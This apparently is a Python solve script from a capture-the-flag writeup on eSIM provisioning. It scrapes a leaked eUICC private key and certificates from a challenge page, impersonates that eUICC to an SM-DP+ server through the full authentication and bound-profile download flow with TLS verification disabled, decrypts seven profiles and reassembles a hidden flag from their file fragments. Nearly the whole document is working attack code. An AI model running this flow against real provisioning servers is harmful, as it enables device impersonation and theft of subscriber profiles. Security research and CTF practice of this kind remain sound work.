import os, re, json, base64, requests
from cryptography import x509
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat
from cryptography.hazmat.primitives.asymmetric import ec
import pySim.esim.rsp as rsp
from pySim.esim import es9p
from pySim.esim.x509_cert import CertAndPrivkey
from pySim.esim.es8p import BoundProfilePackage
from pySim.esim.saip import ProfileElementSequence, FsNodeDF, FsNodeEF
requests.packages.urllib3.disable_warnings()
# Challenge infrastructure redacted for the public writeup.
SMDP_HOST="dpp.REDACTED"          # SM-DP+ hostname from the LPA activation code
PAGE_URL="http://REDACTED/"       # challenge web page hosting the hidden eUICC identity
URL="https://%s/" % SMDP_HOST
peer=es9p.Es9pApiClient(URL, server_cert_verify=False)

def refresh():
    html=requests.get(PAGE_URL,timeout=10).text
    for b64 in re.findall(r'test-euicc : ([A-Za-z0-9+/=]+)', html):
        try:
            j=json.loads(base64.b64decode(b64))
            open('rc/SK_EUICC_ECDSA_NIST.pem','w').write(j['key_pem'])
            open('rc/CERT_EUICC_ECDSA_NIST.der','wb').write(base64.b64decode(j['cert_euicc_der_b64']))
            open('rc/CERT_EUM_ECDSA_NIST.der','wb').write(base64.b64decode(j['cert_eum_der_b64']))
            return j['eid']
        except: pass

def get_frag(mid,ck,eum,pk,eid):
    ei={'svn':b'\x02\x04\x00','euiccCiPKIdListForVerification':[pk],'euiccCiPKIdListForSigning':[pk]}
    r=peer.call_initiateAuthentication({'euiccChallenge':os.urandom(16),'euiccInfo1':ei,'smdpAddress':SMDP_HOST})
    ss1=r['serverSigned1']
    ei2={'profileVersion':b'\x02\x03\x01','svn':b'\x02\x04\x00','euiccFirmwareVer':b'\x23\x42\x00','extCardResource':b'\x81\x01\x00\x82\x04\x00\x04\x9ch\x83\x02"#','uiccCapability':(b'k6\xd3\xc3',32),'javacardVersion':b'\x11\x02\x00','globalplatformVersion':b'\x02\x03\x00','rspCapability':(b'\x9c',6),'euiccCiPKIdListForVerification':[pk],'euiccCiPKIdListForSigning':[pk],'ppVersion':b'\x01\x00\x00','sasAcreditationNumber':'X'}
    es1={'transactionId':bytes.fromhex(r['transactionId']),'serverAddress':ss1['serverAddress'],'serverChallenge':ss1['serverChallenge'],'euiccInfo2':ei2,'ctxParams1':('ctxParamsForCommonAuthentication',{'matchingId':mid,'deviceInfo':{'tac':b'\x35\x23\x01\x45','deviceCapabilities':{}}})}
    sig1=ck.ecdsa_sign(rsp.asn1.encode('EuiccSigned1',es1))
    ac=peer.call_authenticateClient({'transactionId':r['transactionId'],'authenticateServerResponse':('authenticateResponseOk',{'euiccSigned1':es1,'euiccSignature1':sig1,'euiccCertificate':rsp.asn1.decode('Certificate',ck.get_cert_as_der()),'eumCertificate':rsp.asn1.decode('Certificate',eum.public_bytes(Encoding.DER))})})
    smdp_cert=x509.load_der_x509_certificate(ac['smdpCertificate'])
    euicc_ot=ec.generate_private_key(smdp_cert.public_key().public_numbers().curve)
    otpk=euicc_ot.public_key().public_bytes(Encoding.X962,PublicFormat.UncompressedPoint)
    es2={'transactionId':bytes.fromhex(ac['transactionId']),'euiccOtpk':otpk}
    sig2=ck.ecdsa_sign(rsp.asn1.encode('EUICCSigned2',es2)+ac['smdpSignature2'])
    gbp=peer.call_getBoundProfilePackage({'transactionId':ac['transactionId'],'prepareDownloadResponse':('downloadResponseOk',{'euiccSigned2':es2,'euiccSignature2':sig2})})
    bpp=BoundProfilePackage()
    bpp.decode(euicc_ot, eid, gbp['boundProfilePackage'])
    pes=ProfileElementSequence.from_der(bpp.upp)
    frag=[None]
    def walk(n):
        if isinstance(n,FsNodeDF):
            for c in n.children.values(): walk(c)
        elif isinstance(n,FsNodeEF) and '5F3A/4F67' in str(n):
            frag[0]=n.file.body
    walk(pes.mf)
    rec=frag[0][:32]; ln=rec[0]; return rec[1:1+ln]

os.makedirs('rc',exist_ok=True)
eid=refresh()
ck=CertAndPrivkey(); ck.cert_from_der_file("rc/CERT_EUICC_ECDSA_NIST.der"); ck.privkey_from_pem_file("rc/SK_EUICC_ECDSA_NIST.pem")
eum=x509.load_der_x509_certificate(open("rc/CERT_EUM_ECDSA_NIST.der","rb").read())
ci=x509.load_der_x509_certificate(open("rc/CERT_CI_ECDSA_NIST.der","rb").read()) if os.path.exists("rc/CERT_CI_ECDSA_NIST.der") else None
pk=bytes.fromhex("f4a93f8ca68c25e1210297a178c12703e0683d59")
frags={}
for i in range(0,7):
    mid=f"RPROFILE{i:04d}"
    frags[i]=get_frag(mid,ck,eum,pk,eid)
    print(mid, repr(frags[i]))
print("EID",eid)
assembled=b''.join(frags[i] for i in range(0,7))
print("ASSEMBLED(0-6):", assembled.decode('latin1'))
print("ASSEMBLED(1-6):", b''.join(frags[i] for i in range(1,7)).decode('latin1'))
